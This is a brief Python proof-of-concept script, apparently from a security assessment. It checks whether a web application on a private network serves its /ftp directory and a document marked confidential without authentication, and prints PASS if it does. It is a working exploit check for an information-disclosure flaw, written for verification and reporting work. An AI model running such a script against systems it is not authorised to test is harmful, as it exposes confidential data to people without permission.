#!/usr/bin/env python3
"""Reproducible check: unauthenticated /ftp directory and confidential document."""
import http.client
import json
import urllib.request
from urllib.parse import urlparse

BASE = "http://192.168.178.39:3000"


def fetch(path):
    parsed = urlparse(BASE + path)
    conn = http.client.HTTPConnection(parsed.hostname, parsed.port or 80, timeout=10)
    try:
        conn.request("GET", path, headers={"User-Agent": "metis-poc/1.0"})
        resp = conn.getresponse()
        body = b""
        try:
            body = resp.read()
        except http.client.IncompleteRead as exc:
            body = exc.partial
        return resp.status, body.decode("utf-8", "replace")
    finally:
        conn.close()


for path in ("/ftp/", "/ftp/acquisitions.md"):
    status, body = fetch(path)
    assert status == 200, (path, status)
    if path.endswith("acquisitions.md"):
        assert "confidential" in body.lower(), "expected confidential marker"
    else:
        assert "index of" in body.lower() or "directory" in body.lower() or "acquisitions" in body.lower(), "expected directory listing"
    print(json.dumps({"path": path, "status": status, "bytes": len(body)}))
print("PASS: confidential /ftp content accessible without authentication")
